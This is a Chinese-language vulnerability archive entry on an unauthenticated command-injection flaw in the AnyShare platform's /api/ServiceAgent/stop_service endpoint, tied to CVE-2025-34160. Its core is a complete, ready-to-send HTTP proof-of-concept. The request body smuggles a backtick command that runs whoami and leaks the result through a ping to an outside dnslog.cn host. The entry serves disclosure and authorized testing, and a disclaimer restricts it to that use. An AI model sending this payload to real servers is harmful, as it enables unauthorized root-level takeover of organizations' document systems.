---
title: 爱数 AnyShare智能内容管理平台 /api/ServiceAgent/stop_service 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: ''
product: 爱数AnyShare
published: '2025-09-19'
poc: Public
language: http
source: https://gobysec.net/updates#Aishu
biupoc_url: https://poc.biu.life/ti/fvZFnUUrYwEA6ePYX0otqQ-uzD09stpBnQXbOspwzb95rdK4j2H8Ge-hvlx3oh_BtQ0D-qnMoOD6p4j-wyePpRJrGpUFhsJXF0E8YzB0JZQ5ToE1_sLuAOUt32UBNnGg0qGid9WrwX-OGqrYoqZdBdY
references:
- https://ddpoc.com/DVB-2025-10156.html
- https://cn-sec.com/archives/4475844.html
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://www.cvedetails.com/cve/CVE-2025-34160/
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
- https://cn-sec.com/archives/4320091.html
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://xvi.vulbox.com/detail/1965692584361857024
---

# 爱数 AnyShare智能内容管理平台 /api/ServiceAgent/stop_service 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fvZFnUUrYwEA6ePYX0otqQ-uzD09stpBnQXbOspwzb95rdK4j2H8Ge-hvlx3oh_BtQ0D-qnMoOD6p4j-wyePpRJrGpUFhsJXF0E8YzB0JZQ5ToE1_sLuAOUt32UBNnGg0qGid9WrwX-OGqrYoqZdBdY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：爱数AnyShare
- **收录日期**：2025-09-19
- **PoC 状态**：Public

## 描述

爱数 AnyShare智能内容管理平台是由上海爱数信息技术股份有限公司自主研发的一款软硬件一体化产品，主要面向企业级用户，提供非结构化数据管理方案。AnyShare基于私有云存储，面向移动办公、桌面虚拟化、BYOD（自带设备办公）的客户提供私有文档云解决方案，旨在打造组织的统一文档平台。爱数 AnyShare智能内容管理平台接口存在命令执行漏洞，未经身份认证的攻击者可利用该漏洞获取系统root权限。

## PoC

```http
POST /api/ServiceAgent/stop_service HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 36
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

["`ping `whoami`.74fe5m.dnslog.cn`"]
```

独立文件：[`pocs/2025/2025_爱数-anyshare智能内容管理平台-api-serviceagent-stop-service-命令执行漏洞.http`](../../pocs/2025/2025_爱数-anyshare智能内容管理平台-api-serviceagent-stop-service-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Aishu
- https://ddpoc.com/DVB-2025-10156.html
- https://cn-sec.com/archives/4475844.html
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://www.cvedetails.com/cve/CVE-2025-34160/
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
- https://cn-sec.com/archives/4320091.html
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://xvi.vulbox.com/detail/1965692584361857024
